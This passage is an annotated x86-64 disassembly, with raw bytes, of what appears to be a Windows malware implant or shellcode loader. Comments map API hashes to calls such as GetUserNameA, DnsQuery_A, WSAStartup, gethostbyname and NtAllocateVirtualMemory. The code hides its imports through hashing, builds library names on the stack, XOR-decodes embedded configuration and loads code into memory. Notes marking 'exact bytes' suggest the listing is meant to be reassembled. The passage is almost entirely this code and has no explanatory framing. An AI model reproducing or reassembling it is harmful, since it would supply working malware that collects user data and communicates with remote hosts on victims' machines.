00002790: 4c 89 e1                   mov rcx, r12
00002793: ba 07 90 b6 81             mov edx, 0x81b69007   ; API hash 0x81b69007 -> GetUserNameA
00002798: e8 b3 e7 ff ff             call 0xf50
0000279d: 31 c9                      xor ecx, ecx
0000279f: ba 04 01 00 00             mov edx, 0x104
000027a4: 48 89 84 24 30 02 00 00    mov qword ptr [rsp + 0x230], rax
000027ac: e8 4f f1 ff ff             call 0x1900
000027b1: c7 44 24 38 04 01 00 00    mov dword ptr [rsp + 0x38], 0x104
000027b9: 48 8d 54 24 38             lea rdx, [rsp + 0x38]
000027be: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
000027c6: 48 89 c1                   mov rcx, rax
000027c9: ff 94 24 30 02 00 00       call qword ptr [rsp + 0x230]
000027d0: e9 f0 fa ff ff             jmp 0x22c5
000027d5: 45 31 c0                   xor r8d, r8d
000027d8: b8 70 69 00 00             mov eax, 0x6970
000027dd: 48 8d 54 24 60             lea rdx, [rsp + 0x60]
000027e2: 4c 89 e1                   mov rcx, r12
000027e5: c7 44 24 60 64 6e 73 61    mov dword ptr [rsp + 0x60], 0x61736e64   ; literal "dnsa"
000027ed: 66 89 44 24 64             mov word ptr [rsp + 0x64], ax
000027f2: c6 44 24 66 00             mov byte ptr [rsp + 0x66], 0
000027f7: e8 e4 e5 ff ff             call 0xde0
000027fc: ba e2 48 ca f9             mov edx, 0xf9ca48e2   ; API hash 0xf9ca48e2 -> DnsQuery_A
00002801: 4c 89 e1                   mov rcx, r12
00002804: 49 89 c0                   mov r8, rax
00002807: 48 89 84 24 28 02 00 00    mov qword ptr [rsp + 0x228], rax
0000280f: e8 3c e7 ff ff             call 0xf50
00002814: 4c 8b 84 24 28 02 00 00    mov r8, qword ptr [rsp + 0x228]
0000281c: ba 3a c7 49 1d             mov edx, 0x1d49c73a   ; API hash 0x1d49c73a -> DnsFree
00002821: 4c 89 e1                   mov rcx, r12
00002824: 48 89 84 24 58 02 00 00    mov qword ptr [rsp + 0x258], rax
0000282c: e8 1f e7 ff ff             call 0xf50
00002831: 83 7b 08 06                cmp dword ptr [rbx + 8], 6
00002835: 4c 8b 43 10                mov r8, qword ptr [rbx + 0x10]
00002839: 4c 89 e1                   mov rcx, r12
0000283c: 48 89 84 24 60 02 00 00    mov qword ptr [rsp + 0x260], rax
00002844: ba 05 00 00 00             mov edx, 5
00002849: b8 10 00 00 00             mov eax, 0x10
0000284e: 0f 44 d0                   cmove edx, eax
00002851: e8 1a e6 ff ff             call 0xe70
00002856: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
0000285e: 48 89 c1                   mov rcx, rax
00002861: e9 67 fa ff ff             jmp 0x22cd
00002866: ba 33 32 00 00             mov edx, 0x3233
0000286b: 45 31 c0                   xor r8d, r8d
0000286e: 4c 89 e1                   mov rcx, r12
00002871: c6 44 24 3e 00             mov byte ptr [rsp + 0x3e], 0
00002876: 66 89 54 24 3c             mov word ptr [rsp + 0x3c], dx
0000287b: 48 8d 54 24 38             lea rdx, [rsp + 0x38]
00002880: c7 44 24 38 77 73 32 5f    mov dword ptr [rsp + 0x38], 0x5f327377   ; literal "ws2_"
00002888: e8 53 e5 ff ff             call 0xde0
0000288d: ba bf cd 70 54             mov edx, 0x5470cdbf   ; API hash 0x5470cdbf -> WSAStartup
00002892: 4c 89 e1                   mov rcx, r12
00002895: 49 89 c0                   mov r8, rax
00002898: 48 89 84 24 20 02 00 00    mov qword ptr [rsp + 0x220], rax
000028a0: e8 ab e6 ff ff             call 0xf50
000028a5: 4c 8b 84 24 20 02 00 00    mov r8, qword ptr [rsp + 0x220]
000028ad: ba 7c 5d 59 2d             mov edx, 0x2d595d7c   ; API hash 0x2d595d7c -> WSACleanup; literal "|]Y-"
000028b2: 4c 89 e1                   mov rcx, r12
000028b5: 48 89 84 24 38 02 00 00    mov qword ptr [rsp + 0x238], rax
000028bd: e8 8e e6 ff ff             call 0xf50
000028c2: 4c 8b 84 24 20 02 00 00    mov r8, qword ptr [rsp + 0x220]
000028ca: ba 42 fb ae 33             mov edx, 0x33aefb42   ; API hash 0x33aefb42 -> gethostbyname
000028cf: 4c 89 e1                   mov rcx, r12
000028d2: 48 89 84 24 40 02 00 00    mov qword ptr [rsp + 0x240], rax
000028da: e8 71 e6 ff ff             call 0xf50
000028df: 4c 8b 84 24 20 02 00 00    mov r8, qword ptr [rsp + 0x220]
000028e7: ba 2c 9a fb c8             mov edx, 0xc8fb9a2c   ; API hash 0xc8fb9a2c -> inet_ntoa
000028ec: 4c 89 e1                   mov rcx, r12
000028ef: 48 89 84 24 48 02 00 00    mov qword ptr [rsp + 0x248], rax
000028f7: e8 54 e6 ff ff             call 0xf50
000028fc: 48 8d 54 24 60             lea rdx, [rsp + 0x60]
00002901: b9 02 02 00 00             mov ecx, 0x202
00002906: 48 89 84 24 50 02 00 00    mov qword ptr [rsp + 0x250], rax
0000290e: ff 94 24 38 02 00 00       call qword ptr [rsp + 0x238]
00002915: 85 c0                      test eax, eax
00002917: 75 43                      jne 0x295c
00002919: 48 8b 4b 10                mov rcx, qword ptr [rbx + 0x10]
0000291d: ff 94 24 48 02 00 00       call qword ptr [rsp + 0x248]
00002924: 48 85 c0                   test rax, rax
00002927: 74 33                      je 0x295c
00002929: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
0000292d: 48 8b 00                   mov rax, qword ptr [rax]
00002930: 48 85 c0                   test rax, rax
00002933: 74 27                      je 0x295c
00002935: 8b 08                      mov ecx, dword ptr [rax]
00002937: ff 94 24 50 02 00 00       call qword ptr [rsp + 0x250]
0000293e: 48 89 c1                   mov rcx, rax
00002941: 49 89 c5                   mov r13, rax
00002944: e8 77 02 00 00             call 0x2bc0
00002949: 4c 89 e9                   mov rcx, r13
0000294c: 48 89 c2                   mov rdx, rax
0000294f: e8 ac ef ff ff             call 0x1900
00002954: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
0000295c: ff 94 24 40 02 00 00       call qword ptr [rsp + 0x240]
00002963: 48 8b 8c 24 c0 04 00 00    mov rcx, qword ptr [rsp + 0x4c0]
0000296b: e9 5d f9 ff ff             jmp 0x22cd
00002970: 41 55                      push r13
00002972: 4d 89 cd                   mov r13, r9
00002975: 41 54                      push r12
00002977: 55                         push rbp
00002978: 4c 89 c5                   mov rbp, r8
0000297b: 57                         push rdi
0000297c: 56                         push rsi
0000297d: 53                         push rbx
0000297e: 48 89 d3                   mov rbx, rdx
00002981: 48 83 ec 58                sub rsp, 0x58
00002985: 4c 8b a4 24 b0 00 00 00    mov r12, qword ptr [rsp + 0xb0]
0000298d: 48 8b bc 24 b8 00 00 00    mov rdi, qword ptr [rsp + 0xb8]
00002995: 41 8b 84 24 08 03 00 00    mov eax, dword ptr [r12 + 0x308]
0000299d: 85 c0                      test eax, eax
0000299f: 75 1f                      jne 0x29c0
000029a1: 48 83 3b 00                cmp qword ptr [rbx], 0
000029a5: 0f 84 b5 00 00 00          je 0x2a60
000029ab: 48 83 c4 58                add rsp, 0x58
000029af: 5b                         pop rbx
000029b0: 5e                         pop rsi
000029b1: 5f                         pop rdi
000029b2: 5d                         pop rbp
000029b3: 41 5c                      pop r12
000029b5: 41 5d                      pop r13
000029b7: c3                         ret
000029b8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000029c0: 49 8b 94 24 10 03 00 00    mov rdx, qword ptr [r12 + 0x310]
000029c8: 48 89 ce                   mov rsi, rcx
000029cb: 41 b8 01 00 00 00          mov r8d, 1
000029d1: 4c 89 e1                   mov rcx, r12
000029d4: e8 07 e4 ff ff             call 0xde0
000029d9: 48 89 06                   mov qword ptr [rsi], rax
000029dc: 48 89 c2                   mov rdx, rax
000029df: 48 63 40 3c                movsxd rax, dword ptr [rax + 0x3c]
000029e3: 48 01 d0                   add rax, rdx
000029e6: 8b 48 50                   mov ecx, dword ptr [rax + 0x50]
000029e9: 44 8b 50 2c                mov r10d, dword ptr [rax + 0x2c]
000029ed: 8b 40 1c                   mov eax, dword ptr [rax + 0x1c]
000029f0: 4c 89 57 68                mov qword ptr [rdi + 0x68], r10
000029f4: 48 89 ca                   mov rdx, rcx
000029f7: 48 89 47 60                mov qword ptr [rdi + 0x60], rax
000029fb: 48 89 4f 58                mov qword ptr [rdi + 0x58], rcx
000029ff: 48 89 4c 24 48             mov qword ptr [rsp + 0x48], rcx
00002a04: 48 8b 0e                   mov rcx, qword ptr [rsi]
00002a07: e8 f4 ee ff ff             call 0x1900
00002a0c: 48 89 47 50                mov qword ptr [rdi + 0x50], rax
00002a10: 48 8b 06                   mov rax, qword ptr [rsi]
00002a13: 48 85 c0                   test rax, rax
00002a16: 74 89                      je 0x29a1
00002a18: 48 89 47 48                mov qword ptr [rdi + 0x48], rax
00002a1c: 48 8d 44 24 44             lea rax, [rsp + 0x44]
00002a21: 49 89 f0                   mov r8, rsi
00002a24: 4c 89 e1                   mov rcx, r12
00002a27: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00002a2c: 4c 8d 4c 24 48             lea r9, [rsp + 0x48]
00002a31: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00002a38: c7 44 24 20 04 00 00 00    mov dword ptr [rsp + 0x20], 4
00002a40: c7 44 24 44 00 00 00 00    mov dword ptr [rsp + 0x44], 0
00002a48: e8 83 08 00 00             call 0x32d0
00002a4d: 85 c0                      test eax, eax
00002a4f: 75 0f                      jne 0x2a60
00002a51: 48 8b 06                   mov rax, qword ptr [rsi]
00002a54: 48 89 03                   mov qword ptr [rbx], rax
00002a57: 48 85 c0                   test rax, rax
00002a5a: 0f 85 4b ff ff ff          jne 0x29ab
00002a60: 4d 8b 04 24                mov r8, qword ptr [r12]
00002a64: ba 11 15 41 df             mov edx, 0xdf411511   ; API hash 0xdf411511 -> NtAllocateVirtualMemory
00002a69: 4c 89 e1                   mov rcx, r12
00002a6c: e8 df e4 ff ff             call 0xf50
00002a71: 31 d2                      xor edx, edx
00002a73: 41 b8 01 00 00 00          mov r8d, 1
00002a79: 49 89 84 24 60 01 00 00    mov qword ptr [r12 + 0x160], rax
00002a81: 48 89 c1                   mov rcx, rax
00002a84: e8 77 ed ff ff             call 0x1800
00002a89: 49 8b 8c 24 60 01 00 00    mov rcx, qword ptr [r12 + 0x160]
00002a91: 66 41 89 84 24 68 01 00 00 mov word ptr [r12 + 0x168], ax
00002a9a: e8 91 e9 ff ff             call 0x1430
00002a9f: 45 31 c9                   xor r9d, r9d
00002aa2: 49 89 e8                   mov r8, rbp
00002aa5: 4c 89 e1                   mov rcx, r12
00002aa8: 49 89 84 24 70 01 00 00    mov qword ptr [r12 + 0x170], rax
00002ab0: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00002ab7: c7 44 24 30 04 00 00 00    mov dword ptr [rsp + 0x30], 4
00002abf: c7 44 24 28 00 30 00 00    mov dword ptr [rsp + 0x28], 0x3000
00002ac7: 4c 89 6c 24 20             mov qword ptr [rsp + 0x20], r13
00002acc: e8 cf 04 00 00             call 0x2fa0
00002ad1: 85 c0                      test eax, eax
00002ad3: 0f 85 d2 fe ff ff          jne 0x29ab
00002ad9: 48 8b 45 00                mov rax, qword ptr [rbp]
00002add: 48 89 03                   mov qword ptr [rbx], rax
00002ae0: 48 83 c4 58                add rsp, 0x58
00002ae4: 5b                         pop rbx
00002ae5: 5e                         pop rsi
00002ae6: 5f                         pop rdi
00002ae7: 5d                         pop rbp
00002ae8: 41 5c                      pop r12
00002aea: 41 5d                      pop r13
00002aec: c3                         ret
00002aed: 90                         nop
00002aee: 90                         nop
00002aef: 90                         nop
00002af0: 45 31 c0                   xor r8d, r8d
00002af3: 48 85 c9                   test rcx, rcx
00002af6: 74 3c                      je 0x2b34
00002af8: 0f b6 11                   movzx edx, byte ptr [rcx]
00002afb: 4c 8d 49 01                lea r9, [rcx + 1]
00002aff: 84 d2                      test dl, dl
00002b01: 74 31                      je 0x2b34
00002b03: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002b08: 89 d1                      mov ecx, edx
00002b0a: 89 d0                      mov eax, edx
00002b0c: c0 fa 03                   sar dl, 3
00002b0f: 49 83 c1 01                add r9, 1
00002b13: c0 f8 06                   sar al, 6
00002b16: 83 e1 0f                   and ecx, 0xf
00002b19: 83 e2 08                   and edx, 8
00002b1c: 49 c1 e0 04                shl r8, 4
00002b20: 01 c8                      add eax, ecx
00002b22: 09 c2                      or edx, eax
00002b24: 48 0f be c2                movsx rax, dl
00002b28: 41 0f b6 51 ff             movzx edx, byte ptr [r9 - 1]
00002b2d: 49 09 c0                   or r8, rax
00002b30: 84 d2                      test dl, dl
00002b32: 75 d4                      jne 0x2b08
00002b34: 4c 89 c0                   mov rax, r8
00002b37: c3                         ret
00002b38: 90                         nop
00002b39: 90                         nop
00002b3a: 90                         nop
00002b3b: 90                         nop
00002b3c: 90                         nop
00002b3d: 90                         nop
00002b3e: 90                         nop
00002b3f: 90                         nop
00002b40: 48 85 c9                   test rcx, rcx
00002b43: 74 2b                      je 0x2b70
00002b45: 48 85 d2                   test rdx, rdx
00002b48: 74 26                      je 0x2b70
00002b4a: 45 31 c9                   xor r9d, r9d
00002b4d: 4d 85 c0                   test r8, r8
00002b50: 74 18                      je 0x2b6a
00002b52: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002b58: 42 0f b6 04 0a             movzx eax, byte ptr [rdx + r9]
00002b5d: 42 88 04 09                mov byte ptr [rcx + r9], al
00002b61: 49 83 c1 01                add r9, 1
00002b65: 4d 39 c8                   cmp r8, r9
00002b68: 75 ee                      jne 0x2b58
00002b6a: 48 89 c8                   mov rax, rcx
00002b6d: c3                         ret
00002b6e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002b70: 31 c0                      xor eax, eax
00002b72: c3                         ret
00002b73: 90                         nop
00002b74: 90                         nop
00002b75: 90                         nop
00002b76: 90                         nop
00002b77: 90                         nop
00002b78: 90                         nop
00002b79: 90                         nop
00002b7a: 90                         nop
00002b7b: 90                         nop
00002b7c: 90                         nop
00002b7d: 90                         nop
00002b7e: 90                         nop
00002b7f: 90                         nop
00002b80: 48 85 c9                   test rcx, rcx
00002b83: 74 2b                      je 0x2bb0
00002b85: 48 85 d2                   test rdx, rdx
00002b88: 74 26                      je 0x2bb0
00002b8a: 31 c0                      xor eax, eax
00002b8c: eb 0b                      jmp 0x2b99
00002b8e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002b90: 48 83 c0 01                add rax, 1
00002b94: 45 38 c8                   cmp r8b, r9b
00002b97: 75 1f                      jne 0x2bb8
00002b99: 44 0f b6 04 01             movzx r8d, byte ptr [rcx + rax]
00002b9e: 44 0f b6 0c 02             movzx r9d, byte ptr [rdx + rax]
00002ba3: 45 84 c0                   test r8b, r8b
00002ba6: 75 e8                      jne 0x2b90
00002ba8: 41 0f b6 c1                movzx eax, r9b
00002bac: f7 d8                      neg eax
00002bae: c3                         ret
00002baf: 90                         nop
00002bb0: 31 c0                      xor eax, eax
00002bb2: c3                         ret
00002bb3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002bb8: 41 0f b6 c0                movzx eax, r8b
00002bbc: 44 29 c8                   sub eax, r9d
00002bbf: c3                         ret
00002bc0: 31 c0                      xor eax, eax
00002bc2: 48 85 c9                   test rcx, rcx
00002bc5: 74 19                      je 0x2be0
00002bc7: 80 39 00                   cmp byte ptr [rcx], 0
00002bca: 74 1c                      je 0x2be8
00002bcc: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002bd0: 48 83 c0 01                add rax, 1
00002bd4: 80 3c 01 00                cmp byte ptr [rcx + rax], 0
00002bd8: 75 f6                      jne 0x2bd0
00002bda: c3                         ret
00002bdb: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002be0: c3                         ret
00002be1: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002be8: c3                         ret
00002be9: 90                         nop
00002bea: 90                         nop
00002beb: 90                         nop
00002bec: 90                         nop
00002bed: 90                         nop
00002bee: 90                         nop
00002bef: 90                         nop
00002bf0: 48 85 c9                   test rcx, rcx
00002bf3: 74 4b                      je 0x2c40
00002bf5: 48 85 d2                   test rdx, rdx
00002bf8: 74 46                      je 0x2c40
00002bfa: 44 0f b6 0a                movzx r9d, byte ptr [rdx]
00002bfe: 48 89 c8                   mov rax, rcx
00002c01: 45 84 c9                   test r9b, r9b
00002c04: 75 0e                      jne 0x2c14
00002c06: eb 37                      jmp 0x2c3f
00002c08: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002c10: 48 83 c1 01                add rcx, 1
00002c14: 0f b6 01                   movzx eax, byte ptr [rcx]
00002c17: 84 c0                      test al, al
00002c19: 74 25                      je 0x2c40
00002c1b: 41 38 c1                   cmp r9b, al
00002c1e: 75 f0                      jne 0x2c10
00002c20: 45 89 c8                   mov r8d, r9d
00002c23: 31 c0                      xor eax, eax
00002c25: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002c28: 44 38 04 01                cmp byte ptr [rcx + rax], r8b
00002c2c: 75 e2                      jne 0x2c10
00002c2e: 48 83 c0 01                add rax, 1
00002c32: 44 0f b6 04 02             movzx r8d, byte ptr [rdx + rax]
00002c37: 45 84 c0                   test r8b, r8b
00002c3a: 75 ec                      jne 0x2c28
00002c3c: 48 89 c8                   mov rax, rcx
00002c3f: c3                         ret
00002c40: 31 c0                      xor eax, eax
00002c42: c3                         ret
00002c43: 90                         nop
00002c44: 90                         nop
00002c45: 90                         nop
00002c46: 90                         nop
00002c47: 90                         nop
00002c48: 90                         nop
00002c49: 90                         nop
00002c4a: 90                         nop
00002c4b: 90                         nop
00002c4c: 90                         nop
00002c4d: 90                         nop
00002c4e: 90                         nop
00002c4f: 90                         nop
00002c50: 48 85 c9                   test rcx, rcx
00002c53: 74 0b                      je 0x2c60
00002c55: e9 16 00 00 00             jmp 0x2c70   ; GAS-encoding override (exact bytes)
00002c5a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002c60: 31 c0                      xor eax, eax
00002c62: c3                         ret
00002c63: 90                         nop
00002c64: 90                         nop
00002c65: 90                         nop
00002c66: 90                         nop
00002c67: 90                         nop
00002c68: 90                         nop
00002c69: 90                         nop
00002c6a: 90                         nop
00002c6b: 90                         nop
00002c6c: 90                         nop
00002c6d: 90                         nop
00002c6e: 90                         nop
00002c6f: 90                         nop
00002c70: 66 83 39 00                cmp word ptr [rcx], 0
00002c74: 74 49                      je 0x2cbf
00002c76: 31 c0                      xor eax, eax
00002c78: eb 29                      jmp 0x2ca3
00002c7a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002c80: 66 83 7c 41 04 00          cmp word ptr [rcx + rax*2 + 4], 0
00002c86: 4c 8d 40 02                lea r8, [rax + 2]
00002c8a: 74 23                      je 0x2caf
00002c8c: 66 83 7c 41 06 00          cmp word ptr [rcx + rax*2 + 6], 0
00002c92: 4c 8d 40 03                lea r8, [rax + 3]
00002c96: 74 17                      je 0x2caf
00002c98: 48 83 c0 04                add rax, 4
00002c9c: 66 83 3c 41 00             cmp word ptr [rcx + rax*2], 0
00002ca1: 74 15                      je 0x2cb8
00002ca3: 66 83 7c 41 02 00          cmp word ptr [rcx + rax*2 + 2], 0
00002ca9: 4c 8d 40 01                lea r8, [rax + 1]
00002cad: 75 d1                      jne 0x2c80
00002caf: 4c 89 c0                   mov rax, r8
00002cb2: c3                         ret
00002cb3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002cb8: 49 89 c0                   mov r8, rax
00002cbb: 4c 89 c0                   mov rax, r8
00002cbe: c3                         ret
00002cbf: 45 31 c0                   xor r8d, r8d
00002cc2: eb eb                      jmp 0x2caf
00002cc4: 90                         nop
00002cc5: 90                         nop
00002cc6: 90                         nop
00002cc7: 90                         nop
00002cc8: 90                         nop
00002cc9: 90                         nop
00002cca: 90                         nop
00002ccb: 90                         nop
00002ccc: 90                         nop
00002ccd: 90                         nop
00002cce: 90                         nop
00002ccf: 90                         nop
00002cd0: 41 54                      push r12
00002cd2: 56                         push rsi
00002cd3: 48 89 ce                   mov rsi, rcx
00002cd6: 31 c9                      xor ecx, ecx
00002cd8: 53                         push rbx
00002cd9: 48 89 d3                   mov rbx, rdx
00002cdc: ba 44 00 00 00             mov edx, 0x44
00002ce1: 48 83 ec 20                sub rsp, 0x20
00002ce5: e8 16 ec ff ff             call 0x1900
00002cea: 8b 53 0c                   mov edx, dword ptr [rbx + 0xc]
00002ced: 49 89 c4                   mov r12, rax
00002cf0: 48 8b 03                   mov rax, qword ptr [rbx]
00002cf3: 49 89 04 24                mov qword ptr [r12], rax
00002cf7: 8b 43 08                   mov eax, dword ptr [rbx + 8]
00002cfa: 41 89 54 24 0c             mov dword ptr [r12 + 0xc], edx
00002cff: 41 89 44 24 08             mov dword ptr [r12 + 8], eax
00002d04: 85 d2                      test edx, edx
00002d06: 0f 85 84 01 00 00          jne 0x2e90
00002d0c: ba 11 00 00 00             mov edx, 0x11
00002d11: 48 01 d3                   add rbx, rdx
00002d14: 8b 03                      mov eax, dword ptr [rbx]
00002d16: 8b 53 08                   mov edx, dword ptr [rbx + 8]
00002d19: 41 89 44 24 18             mov dword ptr [r12 + 0x18], eax
00002d1e: 8b 43 04                   mov eax, dword ptr [rbx + 4]
00002d21: 41 89 54 24 20             mov dword ptr [r12 + 0x20], edx
00002d26: 41 89 44 24 1c             mov dword ptr [r12 + 0x1c], eax
00002d2b: 85 d2                      test edx, edx
00002d2d: 75 61                      jne 0x2d90
00002d2f: b9 0d 00 00 00             mov ecx, 0xd
00002d34: 48 01 cb                   add rbx, rcx
00002d37: 8b 13                      mov edx, dword ptr [rbx]
00002d39: 41 89 54 24 2c             mov dword ptr [r12 + 0x2c], edx
00002d3e: 85 d2                      test edx, edx
00002d40: 75 77                      jne 0x2db9
00002d42: b9 05 00 00 00             mov ecx, 5
00002d47: 48 01 cb                   add rbx, rcx
00002d4a: 8b 13                      mov edx, dword ptr [rbx]
00002d4c: 41 89 54 24 38             mov dword ptr [r12 + 0x38], edx
00002d51: 85 d2                      test edx, edx
00002d53: 0f 85 c9 00 00 00          jne 0x2e22
00002d59: 0f b6 53 05                movzx edx, byte ptr [rbx + 5]
00002d5d: 89 96 08 03 00 00          mov dword ptr [rsi + 0x308], edx
00002d63: 85 d2                      test edx, edx
00002d65: 74 15                      je 0x2d7c
00002d67: b8 06 00 00 00             mov eax, 6
00002d6c: 48 8d 0c 03                lea rcx, [rbx + rax]
00002d70: e8 8b eb ff ff             call 0x1900
00002d75: 48 89 86 10 03 00 00       mov qword ptr [rsi + 0x310], rax
00002d7c: 48 83 c4 20                add rsp, 0x20
00002d80: 4c 89 e0                   mov rax, r12
00002d83: 5b                         pop rbx
00002d84: 5e                         pop rsi
00002d85: 41 5c                      pop r12
00002d87: c3                         ret
00002d88: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002d90: 48 8d 4b 0c                lea rcx, [rbx + 0xc]
00002d94: e8 67 eb ff ff             call 0x1900
00002d99: 41 8b 4c 24 20             mov ecx, dword ptr [r12 + 0x20]
00002d9e: 49 89 44 24 24             mov qword ptr [r12 + 0x24], rax
00002da3: 85 c9                      test ecx, ecx
00002da5: 74 88                      je 0x2d2f
00002da7: 48 83 c1 0c                add rcx, 0xc
00002dab: 48 01 cb                   add rbx, rcx
00002dae: 8b 13                      mov edx, dword ptr [rbx]
00002db0: 41 89 54 24 2c             mov dword ptr [r12 + 0x2c], edx
00002db5: 85 d2                      test edx, edx
00002db7: 74 89                      je 0x2d42
00002db9: 48 8d 4b 04                lea rcx, [rbx + 4]
00002dbd: e8 3e eb ff ff             call 0x1900
00002dc2: 49 89 44 24 30             mov qword ptr [r12 + 0x30], rax
00002dc7: 48 89 c2                   mov rdx, rax
00002dca: 41 8b 44 24 2c             mov eax, dword ptr [r12 + 0x2c]
00002dcf: 85 c0                      test eax, eax
00002dd1: 74 1a                      je 0x2ded
00002dd3: 31 c9                      xor ecx, ecx
00002dd5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002dd8: 30 04 0a                   xor byte ptr [rdx + rcx], al
00002ddb: 41 8b 44 24 2c             mov eax, dword ptr [r12 + 0x2c]
00002de0: 48 83 c1 01                add rcx, 1
00002de4: 49 8b 54 24 30             mov rdx, qword ptr [r12 + 0x30]
00002de9: 39 c8                      cmp eax, ecx
00002deb: 77 eb                      ja 0x2dd8
00002ded: 48 89 f1                   mov rcx, rsi
00002df0: 45 31 c0                   xor r8d, r8d
00002df3: e8 e8 df ff ff             call 0xde0
00002df8: 41 8b 4c 24 2c             mov ecx, dword ptr [r12 + 0x2c]
00002dfd: 48 89 86 10 02 00 00       mov qword ptr [rsi + 0x210], rax
00002e04: 85 c9                      test ecx, ecx
00002e06: 0f 84 36 ff ff ff          je 0x2d42
00002e0c: 48 83 c1 04                add rcx, 4
00002e10: 48 01 cb                   add rbx, rcx
00002e13: 8b 13                      mov edx, dword ptr [rbx]
00002e15: 41 89 54 24 38             mov dword ptr [r12 + 0x38], edx
00002e1a: 85 d2                      test edx, edx
00002e1c: 0f 84 37 ff ff ff          je 0x2d59
00002e22: 48 8d 4b 04                lea rcx, [rbx + 4]
00002e26: e8 d5 ea ff ff             call 0x1900
00002e2b: 49 89 44 24 3c             mov qword ptr [r12 + 0x3c], rax
00002e30: 48 89 c2                   mov rdx, rax
00002e33: 41 8b 44 24 38             mov eax, dword ptr [r12 + 0x38]
00002e38: 85 c0                      test eax, eax
00002e3a: 74 19                      je 0x2e55
00002e3c: 31 c9                      xor ecx, ecx
00002e3e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002e40: 30 04 0a                   xor byte ptr [rdx + rcx], al
00002e43: 41 8b 44 24 38             mov eax, dword ptr [r12 + 0x38]
00002e48: 48 83 c1 01                add rcx, 1
00002e4c: 49 8b 54 24 3c             mov rdx, qword ptr [r12 + 0x3c]
00002e51: 39 c8                      cmp eax, ecx
00002e53: 77 eb                      ja 0x2e40
00002e55: 48 89 f1                   mov rcx, rsi
00002e58: e8 03 dd ff ff             call 0xb60
00002e5d: 41 8b 44 24 38             mov eax, dword ptr [r12 + 0x38]
00002e62: 85 c0                      test eax, eax
00002e64: 0f 84 ef fe ff ff          je 0x2d59
00002e6a: 0f b6 54 03 04             movzx edx, byte ptr [rbx + rax + 4]
00002e6f: 48 83 c0 05                add rax, 5
00002e73: 89 96 08 03 00 00          mov dword ptr [rsi + 0x308], edx
00002e79: 85 d2                      test edx, edx
00002e7b: 0f 85 eb fe ff ff          jne 0x2d6c
00002e81: 48 83 c4 20                add rsp, 0x20
00002e85: 4c 89 e0                   mov rax, r12
00002e88: 5b                         pop rbx
00002e89: 5e                         pop rsi
00002e8a: 41 5c                      pop r12
00002e8c: c3                         ret
00002e8d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002e90: 48 8d 4b 10                lea rcx, [rbx + 0x10]
00002e94: e8 67 ea ff ff             call 0x1900
00002e99: 41 8b 54 24 0c             mov edx, dword ptr [r12 + 0xc]
00002e9e: 49 89 44 24 10             mov qword ptr [r12 + 0x10], rax
00002ea3: 85 d2                      test edx, edx
00002ea5: 0f 84 61 fe ff ff          je 0x2d0c
00002eab: 48 83 c2 10                add rdx, 0x10
00002eaf: e9 5d fe ff ff             jmp 0x2d11
00002eb4: 90                         nop
00002eb5: 90                         nop
00002eb6: 90                         nop
00002eb7: 90                         nop
00002eb8: 90                         nop
00002eb9: 90                         nop
00002eba: 90                         nop
00002ebb: 90                         nop
00002ebc: 90                         nop
00002ebd: 90                         nop
00002ebe: 90                         nop
00002ebf: 90                         nop
00002ec0: 41 89 c8                   mov r8d, ecx
00002ec3: 0f be ca                   movsx ecx, dl
00002ec6: 44 01 c1                   add ecx, r8d
00002ec9: 89 c8                      mov eax, ecx
00002ecb: c1 e8 08                   shr eax, 8
00002ece: 01 c8                      add eax, ecx
00002ed0: 89 c1                      mov ecx, eax
00002ed2: c1 e1 07                   shl ecx, 7
00002ed5: 31 c8                      xor eax, ecx
00002ed7: c3                         ret
00002ed8: 90                         nop
00002ed9: 90                         nop
00002eda: 90                         nop
00002edb: 90                         nop
00002edc: 90                         nop
00002edd: 90                         nop
00002ede: 90                         nop
00002edf: 90                         nop
00002ee0: 41 89 c8                   mov r8d, ecx
00002ee3: 0f b6 ca                   movzx ecx, dl
00002ee6: 44 01 c1                   add ecx, r8d
00002ee9: 89 c8                      mov eax, ecx
00002eeb: c1 e8 08                   shr eax, 8
00002eee: 01 c8                      add eax, ecx
00002ef0: 89 c1                      mov ecx, eax
00002ef2: c1 e1 07                   shl ecx, 7
00002ef5: 31 c8                      xor eax, ecx
00002ef7: c3                         ret
00002ef8: 90                         nop
00002ef9: 90                         nop
00002efa: 90                         nop
00002efb: 90                         nop
00002efc: 90                         nop
00002efd: 90                         nop
00002efe: 90                         nop
00002eff: 90                         nop
00002f00: 55                         push rbp
00002f01: 48 89 e5                   mov rbp, rsp
00002f04: 41 55                      push r13
00002f06: 4d 89 c5                   mov r13, r8
00002f09: 41 54                      push r12
00002f0b: 49 89 d4                   mov r12, rdx
00002f0e: 53                         push rbx
